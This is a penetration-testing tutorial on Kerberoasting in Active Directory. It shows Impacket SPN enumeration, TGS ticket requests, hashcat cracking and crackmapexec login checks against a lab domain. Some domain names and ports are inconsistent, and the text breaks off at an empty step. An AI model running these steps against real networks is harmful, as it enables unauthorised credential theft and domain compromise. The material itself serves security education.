---
title: "Attacking Active Directory Authentication: Kerberoasting & AS-REP Roasting"
description: "In my previous article on Domain Authentication, I explored how Kerberos and NTLM work in Active Directory, including their authentication flows and key security..."
pubDate: 2026-10-22
category: "Active Directory"
difficulty: "intermediate"
featured: true
order: 2
tags: ["active-directory", "kerberos", "kerberoasting", "as-rep-roasting", "red-team"]
series: "Active Directory"
part: 2
---

In my [previous article on Domain Authentication](https://medium.com/@nimeshnakum3/active-directory-under-the-hood-what-actually-happens-during-domain-authentication-d87e35bcccb7), I explored how Kerberos and NTLM work in Active Directory, including their authentication flows and key security differences.

Understanding these protocols is an important first step, but it is equally important to understand how their underlying mechanisms can be abused when an Active Directory environment is misconfigured or uses weak credentials.

In this article, we will focus on two Kerberos-related attack techniques: **Kerberoasting and AS-REP Roasting**. Both can allow an attacker to obtain authentication-related material and attempt to recover account passwords through offline password cracking, but they target different parts of the Kerberos authentication process and rely on different conditions.

To keep the discussion practical, I will examine both techniques from the perspective of **Windows and Linux attack hosts**, using controlled lab environments to explore the attack workflow, prerequisites, security implications, and defensive measures.

The objective is not just to understand how these attacks work, but also to recognize the Active Directory configurations that make them possible and how defenders can reduce the associated risks.

Let's start with Kerberoasting.

## Kerberoasting

**Kerberoasting** is a post-exploitation attack technique targeting the Kerberos authentication protocol, enabling adversaries to extract encrypted service account credentials from Active Directory.

In such an attack, an authenticated domain user requests a Kerberos ticket for a Service Principal Name (SPN). The retrieved Kerberos ticket is encrypted using a hash derived from the service account’s password. The adversary then works offline to crack the password hash, often using brute-force techniques.

Once the plaintext credentials of the service account are obtained, the adversary can impersonate the account owner and inherit access to any systems, assets, or networks granted to the compromised account.

**Now first let's understand what actually SPN is ?**

 SPNs are unique identifiers that Kerberos uses to map a service instance to a service account in whose context the service is running.
 
**Kerberos authentication** uses SPNs to associate a service instance with a service sign-in account. Doing so allows a client application to request service authentication for an account even if the client doesn't have the account name.

The structure of an SPN consists of three (3) main parts: 
- **Service Class**: the service type, i.e., _SQL, Web, Exchange, File,_ etc.
- **Host** where the service is usually running in the format of **FQDN** _(Fully Qualified Domain Name)_
- **port number**.

For example, below, the Microsoft SQL service runs on the  host on port 1443.

The SPN is `MSSQLSvc/hackycorp.local:1433`


### Why we should use this Attack ?

in order to understand this concept , let's take a scenario , where you are performing a penetration testing on a company let's call it as `hackycorp.local` with the team of yours . And one of the your team member get's creds of the any domain joined account with any other attack types or from the dark web any how . 

Now we have creds of a domain joined account . even though it's just a low privileged user. 

Depending on our position in a network, this attack can be performed in multiple ways:

- From a non-domain joined Linux host using valid domain user credentials.
- From a domain-joined Linux host as root after retrieving the keytab file.
- From a domain-joined Windows host authenticated as a domain user.
- From a domain-joined Windows host with a shell in the context of a domain account.
- As SYSTEM on a domain-joined Windows host.
- From a non-domain joined Windows host using [runas](https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/cc771525\(v=ws.11\)) /netonly.

Before digging deeper into Kerberoasting attacks and how they work, one should understand the architecture of service accounts.

- Service account passwords are the same length and do not expire.
- Most service accounts have elevated permission and are often members of highly privileged groups like Domain Admins providing full admin rights to AD.
- Cracking the service account passwords enables attackers to exploit the Kerberos mechanism and compromise the entire AD domain.

so that service accounts are the most obivious targets for us , to either elevate our privilege or get establish the persistance . 

Now let's understand how this works . 

#### How it Works ?

below is the visual representation of the kerberoasting attack . (taken from the sentialOne's blog)


![Attacking Active Directory Authentication: Kerberoasting & AS-REP Roasting Screenshot](/images/vault/pasted-image-20261022223512.png)


Overall, here are the steps that are commonly used in Kerberoasting attacks:

1. The attacker obtains the necessary permissions to request service tickets from the Kerberos authentication service. This can be done by compromising a legitimate user’s account with the appropriate permissions.
2. The attacker uses the compromised account to request a large number of service tickets from the Kerberos authentication service.
3. The Kerberos authentication service issues the requested service tickets to the attacker.
4. The attacker uses specialized tools to crack the passwords associated with the service tickets.
5. Once the passwords have been cracked, the attacker gains access to the accounts associated with the service tickets.
6. The attacker can now use the compromised accounts to gain unauthorized access to sensitive information or to carry out other malicious activities.
7. The attacker continues to repeat this process, obtaining additional service tickets and cracking the passwords associated with them to gain access to more accounts.
8. The attacker can use the compromised accounts to gain further network access and carry out more advanced attacks, such as moving laterally within the network or deploying malware.


### Let's Perform it Practically

#### Kerberoasting From the Linux Attack Host

From the previous assumed scenario , Now we have creds of the a user called `bob` .Our goal is to escalate our privileges to an administrator by cracking the **bob** service ticket hash.


**Step 1 : Listing SPN Accounts with GetUserSPNs.py**

We first need to identify all the running services mapped to the service account and their privileges through the SPN attribute.

to do so , we can use a tool called GetUserSPNs.py from the Impacket's toolkit . 


```bash
attacker@kali[/]$ GetUserSPNs.py -dc-ip 172.16.15.150 HACKYCORP.LOCAL/bob

Impacket v0.9.25.dev1+20220208.122405.769c3196 - Copyright 2021 SecureAuth Corporation

Password:
ServicePrincipalName                           Name               MemberOf                                                                                  PasswordLastSet             LastLogon  Delegation 
---------------------------------------------  -----------------  ----------------------------------------------------------------------------------------  --------------------------  ---------  ----------
backupjob/veam001.hackycorp.local          BACKUPAGENT        CN=Domain Admins,CN=Users,DC=HACKYCORP,DC=LOCAL                                       2022-02-15 17:15:40.842452  <never>               
sts/hackycorp.local                        SOLARWINDSMONITOR  CN=Domain Admins,CN=Users,DC=HACKYCORP,DC=LOCAL                                       2022-02-15 17:14:48.701834  <never>               
MSSQLSvc/SPSJDB.hackycorp.local:1433       sqlprod            CN=Dev Accounts,CN=Users,DC=HACKYCORP,DC=LOCAL                                        2022-02-15 17:09:46.326865  <never>               
MSSQLSvc/SQL-CL01-01hackycorp.local:49351  sqlqa              CN=Dev Accounts,CN=Users,DC=HACKYCORP,DC=LOCAL                                        2022-02-15 17:10:06.545598  <never>      
...         
```

We can now pull all TGS tickets for offline processing using the `-request` flag. The TGS tickets will be output in a format that can be readily provided to Hashcat or John the Ripper for offline password cracking attempts.

**Step 2:  Requesting all TGS Tickets**


we can request the TGS for all of these SPNs using following command :

```bash
 GetUserSPNs.py -dc-ip 172.16.15.150 HACKYCORP.LOCAL/bob -request 
```

we can also request TGS for specific user also :

```bash
GetUserSPNs.py -dc-ip 172.16.15.150 HACKYCORP.LOCAL/bob -request-user sqldev
 
Impacket v0.9.25.dev1+20220208.122405.769c3196 - Copyright 2021 SecureAuth Corporation

Password:
ServicePrincipalName                           Name    MemberOf                                             PasswordLastSet             LastLogon  Delegation 
---------------------------------------------  ------  ---------------------------------------------------  --------------------------  ---------  ----------
MSSQLSvc/DEV-PRE-SQL.hackycorp.local:1433  sqldev  CN=Domain Admins,CN=Users,DC=INLANEFREIGHT,DC=LOCAL  2022-02-15 17:13:31.639334  <never>               


$krb5tgs$23$*sqldev$INLANEFREIGHT.LOCAL$INLANEFREIGHT.LOCAL/sqldev*$4ce5b71188b357b26032321529762c8a$1bdc5810b36c8e485ba08fcb7ab273f778115...
```

**Step 3 : Saving the TGS to output file :**

```bash
attacker@kali[/]$ GetUserSPNs.py -dc-ip 172.16.15.150 HACKYCORP.LOCAL/bob -request-user sqldev -outputfile sqldev_tgs

Impacket v0.9.25.dev1+20220208.122405.769c3196 - Copyright 2021 SecureAuth Corporation

Password:
ServicePrincipalName                           Name    MemberOf                                             PasswordLastSet             LastLogon  Delegation 
---------------------------------------------  ------  ---------------------------------------------------  --------------------------  ---------  ----------
MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433  sqldev  CN=Domain Admins,CN=Users,DC=HACKYCORP,DC=LOCAL  2022-02-15 17:13:31.639334  <never>
```


Here we've written the TGS ticket for the `sqldev` user to a file named `sqldev_tgs`. Now we can attempt to crack the ticket offline using Hashcat hash mode `13100`


**Step 4 : Cracking the ticket Offline with the HashCat**

```bash
attacker@kali[/]$ hashcat -m 13100 sqldev_tgs /usr/share/wordlists/rockyou.txt 

hashcat (v6.1.1) starting...

<SNIP>

$krb5tgs$23$*sqldev$INLANEFREIGHT.LOCAL$INLANEFREIGHT.LOCAL/sqldev*$81f3efb5827a05f6ca196990e67bf751$f0f5fc941f17458eb17b01df6eeddce8a0f6b3c605112c5a71d5f66b976049de4b0d173100edaee42cb...ba1f0577306555b2cbdf036c5824ccffa1c880e2196c0432bc46da9695a925d47febd3be10104dd86877c90e02cb0113a38ea4b7e4483a7b18b15587524d236d5c67175f7142cc75b1ba05b2395e4e85262365044d272876f500cb511001850a390880d824aec2c452c727beab71f56d8189440ecc3915c148a38eac06dbd27fe6817ffb1404c1f:==🔴database!==
                                                 
Session..........: hashcat
Status...........: Cracked
Hash.Name........: Kerberos 5, etype 23, TGS-REP
Hash.Target......: $krb5tgs$23$*sqldev$INLANEFREIGHT.LOCAL$INLANEFREIG...404c1f
Time.Started.....: Tue Feb 15 17:45:29 2022, (10 secs)
Time.Estimated...: Tue Feb 15 17:45:39 2022, (0 secs)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   821.3 kH/s (11.88ms) @ Accel:64 Loops:1 Thr:64 Vec:8
Recovered........: 1/1 (100.00%) Digests
Progress.........: 8765440/14344386 (61.11%)
Rejected.........: 0/8765440 (0.00%)
Restore.Point....: 8749056/14344386 (60.99%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidates.#1....: davius07 -> darten170

Started: Tue Feb 15 17:44:49 2022
Stopped: Tue Feb 15 17:45:41 2022
```


We've successfully cracked the user's password as `database!`. From here, we could perform post-exploitation and continue to enumerate the domain for other paths to compromise and other notable flaws and misconfigurations.

##### Testing Authentication against a Domain Controller

```bash
attacker@kali[/]$ sudo crackmapexec smb 172.16.15.150 -u sqldev -p database!

SMB         172.16.15.150      445    ACADEMY-EA-DC01  [*] Windows 10.0 Build 17763 x64 (name:ACADEMY-EA-DC01) (domain:INLANEFREIGHT.LOCAL) (signing:True) (SMBv1:False)
SMB         172.16.15.150      445    ACADEMY-EA-DC01  [+] INLANEFREIGHT.LOCAL\sqldev:database! (Pwn3d!)
```

#### Kerberoasting From the Linux Attack Host

Now that we already have understood the actual attack , Now here i only showing the attack in action using windows as attack host . 

Step 1:
